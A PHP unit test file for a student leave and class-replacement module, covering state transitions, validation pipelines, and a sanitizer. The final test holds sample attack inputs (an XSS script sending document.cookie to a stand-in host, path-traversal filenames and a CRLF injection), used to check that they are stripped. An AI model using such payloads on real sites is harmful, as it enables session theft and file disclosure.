<?php

/**
 * Author: Chen Zhi Yi (2509817)
 * Module: Module 3 - Leave Application & Quota Management Unit Tests
 * Description: Unit tests verifying State Pattern lifecycle transitions/invariants,
 *              Chain of Responsibility validation pipelines, and LeaveAndReplacementSanitizer
 *              defenses against XSS and path traversal.
 */

namespace Tests\Unit;

use App\Models\ClassSession;
use App\Models\LeaveQuota;
use App\Models\Student;
use App\Models\Teacher;
use App\Models\Venue;
use App\Models\VenueUnavailability;
use App\Patterns\Chain\Contexts\LeaveValidationContext;
use App\Patterns\Chain\Contexts\ReplacementValidationContext;
use App\Patterns\Chain\Pipelines\LeaveApplicationValidationPipeline;
use App\Patterns\Chain\Pipelines\ReplacementRequestValidationPipeline;
use App\Patterns\State\RequestStateContext;
use App\Services\Leave\LeaveAndReplacementSanitizer;
use Carbon\Carbon;
use Database\Seeders\AttendChainModule3Seeder;
use DomainException;
use Illuminate\Foundation\Testing\RefreshDatabase;
use InvalidArgumentException;
use Tests\TestCase;

class Module3StateAndChainPatternTest extends TestCase
{
    use RefreshDatabase;

    public function test_state_pattern_allows_valid_transitions_from_pending(): void
    {
        $approveCtx = RequestStateContext::fromStatus('pending');
        $this->assertTrue($approveCtx->getState()->canApprove());
        $this->assertTrue($approveCtx->getState()->canReject());
        $this->assertTrue($approveCtx->getState()->canCancel());

        $result = $approveCtx->approve(1, 'Approved with MC');
        $this->assertSame('pending', $result->previousStatus);
        $this->assertSame('approved', $result->newStatus);
        $this->assertSame('approved', $approveCtx->status());
        $this->assertFalse($approveCtx->getState()->canApprove());

        $rejectCtx = RequestStateContext::fromStatus('pending');
        $rejectResult = $rejectCtx->reject(1, 'Insufficient documentation');
        $this->assertSame('rejected', $rejectResult->newStatus);
        $this->assertSame('rejected', $rejectCtx->status());

        $cancelCtx = RequestStateContext::fromStatus('pending');
        $cancelResult = $cancelCtx->cancel('Withdrawn by student');
        $this->assertSame('cancelled', $cancelResult->newStatus);
        $this->assertSame('cancelled', $cancelCtx->status());
    }

    public function test_state_pattern_blocks_illegal_transitions_from_terminal_states(): void
    {
        $approvedCtx = RequestStateContext::fromStatus('approved');

        $this->expectException(DomainException::class);
        $approvedCtx->approve(1, 'Duplicate approval attempt');
    }

    public function test_state_pattern_rejects_unknown_status_identifier(): void
    {
        $this->expectException(InvalidArgumentException::class);
        RequestStateContext::fromStatus('archived_invalid');
    }

    public function test_chain_of_responsibility_validates_leave_dates_overlap_and_quota(): void
    {
        $this->seed(AttendChainModule3Seeder::class);

        $pipeline = new LeaveApplicationValidationPipeline();
        $studentWei = Student::query()->where('student_number', '25WMR09801')->firstOrFail();

        // 1. Overlapping with seeded approved leave (2026-10-13 to 2026-10-14) fails in DuplicateLeaveOverlapHandler
        $overlapCtx = new LeaveValidationContext(
            student: $studentWei,
            leaveType: 'medical',
            startDate: '2026-10-14',
            endDate: '2026-10-15',
        );
        $pipeline->validate($overlapCtx);
        $this->assertFalse($overlapCtx->isValid());
        $this->assertArrayHasKey('start_date', $overlapCtx->errors());

        // 2. Exceeding remaining annual quota fails in QuotaBalanceCheckHandler
        $quota = LeaveQuota::query()->where('student_id', $studentWei->id)->firstOrFail();
        $quota->update(['used_days' => 9, 'pending_days' => 0]);

        $quotaExceededCtx = new LeaveValidationContext(
            student: $studentWei,
            leaveType: 'personal',
            startDate: '2026-12-01',
            endDate: '2026-12-03', // 3 days > 1 remaining day
        );
        $pipeline->validate($quotaExceededCtx);
        $this->assertFalse($quotaExceededCtx->isValid());
        $this->assertArrayHasKey('quota', $quotaExceededCtx->errors());
    }

    public function test_chain_of_responsibility_validates_replacement_hours_and_venue_conflict(): void
    {
        $this->seed(AttendChainModule3Seeder::class);

        $pipeline = new ReplacementRequestValidationPipeline();
        $teacher = Teacher::query()->where('staff_number', 'STF-1042')->firstOrFail();
        $venue = Venue::query()->where('code', 'DK-B204')->firstOrFail();

        $freeSession = ClassSession::query()
            ->whereDoesntHave('classReplacementRequests')
            ->whereHas('timetableSlot.class', fn ($q) => $q->where('teacher_id', $teacher->id))
            ->firstOrFail();

        // 1. Sunday scheduling is rejected by SessionOwnershipAndOperatingHoursHandler
        $sundayCtx = new ReplacementValidationContext(
            originalSession: $freeSession,
            teacher: $teacher,
            proposedDate: '2026-11-29', // Sunday
            proposedStartTime: '10:00:00',
            proposedEndTime: '12:00:00',
            proposedVenue: $venue,
        );
        $pipeline->validate($sundayCtx);
        $this->assertFalse($sundayCtx->isValid());
        $this->assertArrayHasKey('proposed_date', $sundayCtx->errors());

        // 2. Venue unavailability is flagged by VenueAvailabilityConflictHandler
        VenueUnavailability::query()->create([
            'venue_id' => $venue->id,
            'starts_at' => Carbon::parse('2026-12-05 09:00:00'),
            'ends_at' => Carbon::parse('2026-12-05 13:00:00'),
            'reason' => 'Network switch maintenance',
        ]);

        $conflictCtx = new ReplacementValidationContext(
            originalSession: $freeSession,
            teacher: $teacher,
            proposedDate: '2026-12-05', // Saturday
            proposedStartTime: '10:00:00',
            proposedEndTime: '12:00:00',
            proposedVenue: $venue,
            strictConflictRejection: true,
        );
        $pipeline->validate($conflictCtx);
        $this->assertTrue($conflictCtx->hasVenueConflict);
        $this->assertFalse($conflictCtx->isValid());
        $this->assertArrayHasKey('proposed_venue_id', $conflictCtx->errors());
    }

    public function test_sanitizer_strips_xss_and_prevents_attachment_path_traversal(): void
    {
        $sanitizer = new LeaveAndReplacementSanitizer();

        $dirtyReason = "<script>fetch('https://evil.test?c='+document.cookie)</script>High fever &amp; clinic visit.\x00";
        $cleanReason = $sanitizer->sanitizeText($dirtyReason);
        $this->assertStringNotContainsString('<script>', $cleanReason);
        $this->assertStringNotContainsString("\x00", $cleanReason);
        $this->assertStringContainsString('High fever', $cleanReason);

        $traversalFile = '../../../../../etc/passwd.sh';
        $cleanFile = $sanitizer->sanitizeAttachmentName($traversalFile);
        $this->assertNotNull($cleanFile);
        $this->assertStringNotContainsString('..', $cleanFile);
        $this->assertStringNotContainsString('/', $cleanFile);
        $this->assertStringEndsWith('.pdf', $cleanFile);

        $traversalRef = "..\\..\\windows\\system32\\cmd.exe\r\nInjected:1";
        $cleanRef = $sanitizer->sanitizeAttachmentReference($traversalRef);
        $this->assertNotNull($cleanRef);
        $this->assertStringNotContainsString('..', $cleanRef);
        $this->assertStringNotContainsString('\\', $cleanRef);
        $this->assertStringNotContainsString("\r", $cleanRef);
    }
}
